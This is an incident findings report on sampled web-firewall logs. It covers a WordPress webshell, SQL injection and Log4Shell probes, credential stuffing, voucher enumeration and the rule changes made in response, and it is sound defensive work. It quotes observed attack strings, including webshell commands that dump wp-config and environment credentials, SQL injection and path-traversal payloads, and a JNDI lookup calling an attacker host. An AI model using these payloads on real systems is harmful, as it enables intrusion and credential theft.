# Part 1: findings from the edge logs (tasks 1, 3 and 4)

## Summary

- **The WordPress blog is compromised.** A webshell (`cache.php` in uploads) answered commands all week. It returned the WordPress DB password and **AWS credentials from the VM's environment** (F-1). This is an incident, not a WAF tuning item: isolate and rebuild the VM, rotate everything it held, and check where those AWS keys were used.
- **The API skips the managed WAF.** Old rule #2 skips the Cloudflare Managed Ruleset for all of `/api/`. SQL injection reached the database on `/api/v1/search` (36 requests, 500 errors with DB messages). The same payloads were blocked on `/blog/` (F-2).
- **Credential stuffing succeeded 4 times.** 900 logins came from 60 IPs, at most 15 per IP, so the per-IP rate limit never fired (F-3).
- **One IP enumerated vouchers, and 1 in 5 guesses was valid** (F-6). There was no rate limit on that endpoint.
- **Our own rules hurt customers.** Old rule #4 blocked the Android media downloader (85 × 403, F-7). The login rate limit blocked a school during class (F-8).

The new `zone.tf` stops every High and Medium pattern below. I checked this by replaying the 7-day sample against a model of the new rules (`replay_rules.py`). It blocks no request from the mobile apps, the Android downloader or blog readers (see [Verification](#verification)).

**Framework mapping:** each finding is mapped to MITRE ATT&CK, NIST CSF 2.0, SOC 2, ISO 27001 and OWASP/CWE, with key risk indicators, in [`COVERAGE.md`](../COVERAGE.md).

## Method

The log is `http-requests.jsonl` (2,703 sampled requests, 7 to 13 Jul 2026), which is not committed. All counts come from `jq` and are **lower bounds, because the log is a sample**. The queries are listed next to each finding. A first pass grouped requests by path, User-Agent, ASN and `responseNote`:

```sh
jq -r '"\(.host) \(.method) \(.path)"' http-requests.jsonl | sort | uniq -c | sort -rn
jq -r '.responseNote' http-requests.jsonl | sort | uniq -c | sort -rn
jq -r '"\(.clientASN) \(.clientCountry)"' http-requests.jsonl | sort | uniq -c | sort -rn
```

## Patterns (task 1)

| # | Pattern | Stopped before? | Severity |
|---|---|---|---|
| F-1 | Webshell on the blog: command execution, credential theft | **No** (16/16 allowed) | **High** |
| F-2 | SQL injection + Log4Shell on `/api/v1/search` | **No** (36 skipped the managed WAF) | **High** |
| F-3 | Distributed credential stuffing on `/api/v1/auth/login` | **No** (900 allowed, 4 successes) | **High** |
| F-6 | Voucher code enumeration on `/api/v2/vouchers/check` | **No** (640 allowed, 130 valid) | **High** |
| F-5 | WordPress `xmlrpc.php` multicall brute force | **No** (rule #3 disabled) | Medium |
| F-4 | WordPress `wp-login.php` POST brute force | **No** (rule #13 is GET-only) | Medium |
| F-7 | *Self-inflicted:* Android media downloader blocked | n/a (our rule #4 caused it) | Medium |
| F-8 | *Self-inflicted:* login rate limit blocks a school NAT | n/a (our rate limit caused it) | Low |
| F-9 | Internet scanners (`.env`, `.git`, `phpinfo`, `wp-config.bak`, `/api/v0`) | Yes (30/30 blocked) | Low |

### F-1 Webshell on the WordPress VM (High)

- **What:** `GET/POST /blog/wp-content/uploads/2026/07/cache.php?c=<command>` runs shell commands as `www-data`.
- **Evidence:** 16 requests from `198.51.100.210` and `198.51.100.211` (AS64504, RU), all `status 200, securityAction allow`. The `responseNote` field shows `uid=33(www-data)` (`c=id`), `Linux blog-01` (`c=uname -a`), `define('DB_PASSWORD', ...)` (`c=cat ../../../wp-config.php`) and **`AWS_ACCESS_KEY_ID=... DB_HOST=...` (`c=env`, 3 times)**. Three POSTs returned `binary upload accepted`, so the attacker added tools. The first request (07 Jul 01:28) already finds the file, so **the upload happened before the sample starts**.
  ```sh
  jq -c 'select(.path|test("cache.php"))|[.ts,.clientIP,.method,.query,.status,.securityAction,.responseNote]' http-requests.jsonl
  ```
- **Severity: High.** The attacker has code execution on a host that holds AWS credentials and a database password.
- **Beyond the WAF:** Treat this as an incident.
  1. Snapshot the disk for forensics, then isolate the VM. Edge rule #1 is not enough, because the attacker can reach the origin directly at `198.51.100.40` (NETWORK.md).
  2. Rotate the WordPress DB password and **the AWS key from the VM's environment**. Search CloudTrail for that key from any IP other than the VM.
  3. Rebuild from a clean image with updated plugins, and stop PHP from executing in `uploads/` at the web server too.
  4. Find the entry point: plugin CVE or brute-forced admin (F-4, F-5).

### F-2 SQL injection and Log4Shell probes on the API (High)

- **What:** From `203.0.113.200` (AS64502, DE): `' UNION SELECT email,password_hash FROM users--`, `' OR '1'='1`, `../../../etc/passwd` and `${jndi:ldap://203.0.113.200:1389/...}` in `q=`. The JNDI string is also in the User-Agent on every request (46).
- **Evidence:** 36 requests on `/api/v1/search` show `securityAction=skip, securityRule="Skip WAF for API"`. The UNION and OR payloads return **500 with `DB error: column count mismatch` / `syntax error at or near "OR"`**. That means the input reaches the SQL parser: the endpoint is injectable, and the attacker is working out the column count. The same IP sent the same payloads to `/blog/` (10 requests), and the Managed Ruleset blocked all 10. The only difference is old rule #2.
  ```sh
  jq -c 'select(.clientIP=="203.0.113.200")|[.ts,.path,.query,.status,.securityAction,.securityRule,.responseNote]' http-requests.jsonl
  ```
- **Severity: High.** It is an injectable query on the user table with a payload aimed at `password_hash`. No successful UNION appears in the sample, but the sample cannot prove that none happened.
- **Beyond the WAF:**
  - Fix the query in the API (parameterised statements). The WAF only buys time.
  - Check the DB and API logs for a 200 response to a UNION from this IP since the skip rule was added.
  - Check whether any Java service resolves JNDI, and whether egress to `203.0.113.200:1389` happened (VPC flow logs).
  - Return generic errors instead of DB messages.

### F-3 Distributed credential stuffing on the login API (High)

- **What:** 900 `POST /api/v1/auth/login` from **60 IPs in AS64501**, spread over TR, US, IN, ID and BR. They came on 10 Jul between 13:00 and 14:06 UTC, at **most 15 attempts per IP**, under a fake browser User-Agent (`Chrome/109.0`). No app traffic comes from that ASN.
- **Evidence:** 896 `invalid credentials` and **4 `login success`**: at 13:20 (`198.51.100.102`), 13:38 (`.140`), 13:39 (`.138`) and 14:00 (`.139`). The 30/60s per-IP rate limit never fired.
  ```sh
  jq -r 'select(.path=="/api/v1/auth/login" and .clientASN==64501)|.clientIP' http-requests.jsonl | sort | uniq -c | sort -rn | head -3
  jq -c 'select(.clientASN==64501 and .responseNote=="login success")|[.ts,.clientIP,.clientCountry]' http-requests.jsonl
  ```
- **Severity: High.** There are four confirmed account takeovers, and probably more because the log is sampled.
- **Beyond the WAF:**
  - Find the 4 accounts in the API logs (by timestamp and IP), revoke their sessions and tokens, force a password reset and tell the users.
  - Add per-account throttling and a check against breached passwords, and offer MFA.
  - Alert on the login failure rate. The edge rule (block AS64501 on auth paths) is a stopgap: the next wave will come from another proxy network.

### F-6 Voucher enumeration (High)

- **What:** `POST /api/v2/vouchers/check` from one IP, `198.51.100.77` (AS64503, SG, `python-httpx/0.27.0`), from 10 to 13 Jul.
- **Evidence:** 640 requests: **130 `{"valid": true}`**, 510 `{"valid": false}`. No rule acted.
  ```sh
  jq -r 'select(.path=="/api/v2/vouchers/check")|"\(.clientIP) \(.userAgent) \(.responseNote)"' http-requests.jsonl | sort | uniq -c
  ```
- **Severity: High.** It is direct revenue loss, and the voucher keyspace is clearly far too small: a 20% hit rate on guesses.
- **Beyond the WAF:**
  - Invalidate or monitor the 130 codes the attacker found. Get them from the API logs, because the edge log does not hold codes.
  - Generate long random codes (128 bits), and require login before checking a code.
  - Limit failed checks per account.
  - Rate limiting slows one IP down, but it cannot fix a guessable code (task 3).

### F-5 WordPress xmlrpc.php multicall (Medium)

- **What:** 150 `POST /blog/xmlrpc.php` from `203.0.113.45` and `203.0.113.46` (AS64500, NL). Each request is a `system.multicall` with about 500 `wp.getUsersBlogs` calls, which is **about 75,000 password guesses** in 150 requests.
- **Evidence:** the `responseNote` is `system.multicall with ~500 wp.getUsersBlogs calls; all faultCode 403`. Rule #3 is disabled with the note `"marketing plugin needs it", ticket pending`.
- **Severity: Medium.** No guess succeeded and the target is the blog, not customer data. The volume still makes eventual success likely, and the blog is already compromised (F-1).
- **Beyond the WAF:** Find out which plugin "needs" xmlrpc (usually Jetpack) and allow only its documented source, or replace it. Disable xmlrpc in WordPress too.

### F-4 WordPress login brute force via POST (Medium)

- **What:** the same two IPs sent 260 `POST /blog/wp-login.php`, and all of them got `incorrect password`. Their 12 GETs were challenged and never solved. Rule #13 has `http.request.method eq "GET"`, so the **POSTs bypass the challenge entirely**.
- **Severity: Medium.** It is the same reasoning as F-5. Together they are a plausible route to the F-1 compromise.
- **Beyond the WAF:** Put WordPress admin behind Cloudflare Access with Google SSO (NETWORK.md), and add 2FA for WordPress accounts.

### F-7 Self-inflicted: Android media downloader blocked (Medium)

- **Evidence:** all 85 blocks by `Block scripted clients` are `GET /api/v1/media/download` with a plain `okhttp/4.x` UA, from residential ISPs in DE, FR, PL, ES and IT. That is exactly the known downloader behaviour in CONTEXT.md, until app v6. The same endpoint serves 122 requests with `LearnApp/` UAs fine.
- **Severity: Medium.** Every Android user fails to download lesson media. The new rule #9 allows plain okhttp on that one path only.

### F-8 Self-inflicted: login rate limit blocks a school (Low)

- **Evidence:** `203.0.113.150` (AS3320, DE) sent 44 app logins in the minute 07:00 UTC on 9 Jul, during class hours, from a mix of iOS and Android app versions. That is a school NAT. 30 were allowed and 14 rate-limited.
- **Severity: Low.** It is limited to class start, but it is a customer-facing failure that the attack it targets (F-3) does not even trigger.

### F-9 Scanners (Low, noise)

- **Evidence:** 30 `zgrab` requests from cloud ASNs (AS14061, AS16509, AS396982) to `/.env`, `/api/.env`, `/.git/config`, `/phpinfo.php`, `/blog/wp-config.php.bak` and `/api/v0/users`. All 30 were blocked by rules #7, #8, #15 and #18.
- **Severity: Low.** The existing rules work, so I merged them into one rule.

## Rate limiting gap (task 3)

**`/api/v2/vouchers/check` has no rate limit (F-6).** It lets anyone turn guesses into valid vouchers. In the sample, one IP found 130 valid codes in 4 days.

I added the second (last) Pro rate limiting rule: **20 requests per 60 s per IP on `/api/v2/vouchers/`, then a 600 s block.**
- **Threshold:** a person types a code a handful of times, and a class redeeming codes at the same moment from one NAT stays under 20 a minute. At 20/min, a single IP is slowed to one try every 3 s. I cannot give the attacker's true rate, because the log is sampled.
- **Period:** 60 s is the longest window Pro allows. A long window catches slow scripts better than a 10 s one.
- **Why it is not enough:** rate limiting is the right tool against one fast IP, and the wrong tool against what really happened, which is a small keyspace. A patient attacker spreads guesses over many IPs, as F-3 did. The real fixes are in the app: long random codes, login required, and a per-account failure limit. The edge also blocks the tool (`python-httpx`, rule #9) and the ASN on this path (rule #10).

I also changed the existing login limit from 30 to 100 per 60 s (F-8). It only protects against single-IP brute force. Per-account limits in the API are what stop F-3.

## Tokens in URLs (task 4)

1. `access_token` sits in the query string (207 requests to `/api/v1/media/download`). HTTPS encrypts it on the wire, but URLs are **logged in clear at every hop**: Cloudflare logs (this file holds 207 usable JWTs), the ALB, ingress and app logs, and analytics. They also leak through `Referer` headers, browser history and crash reporters.
2. The JWT is short-lived (15 min, decoded `exp`), which limits replay, but anyone with log access can still download any user's media inside that window.
3. **App:** send the token in `Authorization: Bearer`. For media, issue a single-use, path-bound signed URL valid for about 60 s instead of the user's JWT, and set `Referrer-Policy: no-referrer`.
4. **Edge, until the app ships:** a Transform Rule removes `access_token` from what is logged, and the API rejects tokens older than a few minutes. Purge the existing logs that hold tokens.

## Rule changes (18 → 12 + 1 temporary)

| Old | Rule | Decision | Why |
|---|---|---|---|
| #1 | Allow office IPs to wp-admin (skip all) | **Removed** (merged into new #12) | It exempted the office from *every* custom rule, including future blocks. The office exemption now lives only in the login challenge. Target state: Access with SSO. |
| #2 | Skip managed WAF for `/api/` | **Replaced** by a temporary path-list skip (new #7), target empty | Root cause of F-2 |
| #3 | Block xmlrpc (disabled) | **Re-enabled** (new #3) | F-5 |
| #4 | Block okhttp/curl/Go | **Rewritten** (new #9) | False positive F-7, adds the tools seen in F-6 |
| #5 | Sanctioned countries | Kept (new #5) | Compliance |
| #6 | `cf.threat_score gt 30` | **Removed** | Zero matches in 7 days. Cloudflare has deprecated `cf.threat_score` ([field reference](https://developers.cloudflare.com/ruleset-engine/rules-language/fields/reference/cf.threat_score/)), so it uses a slot and protects nothing |
| #7, #8, #15, #18 | Dotfiles, wp-config, API v0, PHP outside /blog | **Merged** (new #2), same matches | Frees 3 slots |
| #9 | Verified bots skip | Kept, **moved below the hard blocks** (new #8) | So bots still get blocked on bad paths and exploit strings |
| #10, #11, #12 | Old IOC lists 2025-09/12, 2026-03 | **Removed**, replaced by an IP List (new #4) | All 6 IPs are in `198.18.0.0/15`, the RFC 2544 benchmarking range, which never appears as a public source. These rules cannot match and are probably a data error. IOCs belong in a list with expiry |
| #13 | Challenge wp-login outside office (GET only) | **Rewritten** (new #12): all methods + wp-admin | F-4 |
| #14, #16 | WebDAV methods, empty UA | **Merged** (new #11) | Frees a slot |
| #17 | Temp scraper block (disabled) | **Removed** | Disabled since April; disabled rules still count toward the 20 |
| new | #1 PHP in uploads, #6 JNDI strings, #10 abusive ASNs on auth/vouchers | Added | F-1, F-2, F-3/F-6 |

This leaves 7 free slots for incident response.

## Verification

`replay_rules.py` re-implements the new expressions and the rate limits in Python and replays the sample. `--no-ioc` turns off the IP list, to show the structural rules work alone.

```text
$ python3 replay_rules.py http-requests.jsonl --no-ioc
F-1 webshell                    block=16
F-2 sqli/log4shell              block=46
F-3 credential stuffing         block=900
F-4 wp-login brute force        managed_challenge=260
F-5 xmlrpc multicall            block=150
F-6 voucher enumeration         block=640
F-9 scanners                    block=30
LEGIT android media downloader  allow=85     (old config: block=85)
LEGIT blog reader               allow=91
LEGIT mobile app                allow=473    (old config: 14 rate-limited)
```

Limits of this check:
- It is a model, not Cloudflare.
- F-2 is caught here by the JNDI User-Agent. A careful attacker drops it, and then the SQLi depends on the managed ruleset, which can only be shown in production (ROLLOUT.md).
- The sample has no traffic from the web app (`app.learnapp.example`), so browser logins are untested.
- `terraform validate` passes for the pinned provider. `terraform plan` (offline, dummy token) renders all 12 rules plus the staging rule when its variable is set.

## Inconsistencies in the handover

- CONTEXT says 18 rules are "in use", but 2 are disabled (#3, #17). They still count toward the 20.
- The IOC rules (#10 to #12) use benchmarking addresses (see the table above).
- The Managed Ruleset is "enabled at zone level" but is not in Terraform, which is drift. It should be imported, so that the next person cannot change it silently.
- The User-Agent strings in the log are shortened: there is no `AppleWebKit` even for real readers. I first considered blocking "malformed browser UAs", but the legitimate blog readers have the same shape, so I dropped the idea.
- The rate limit called "Login" covers all of `/api/v1/auth/`.
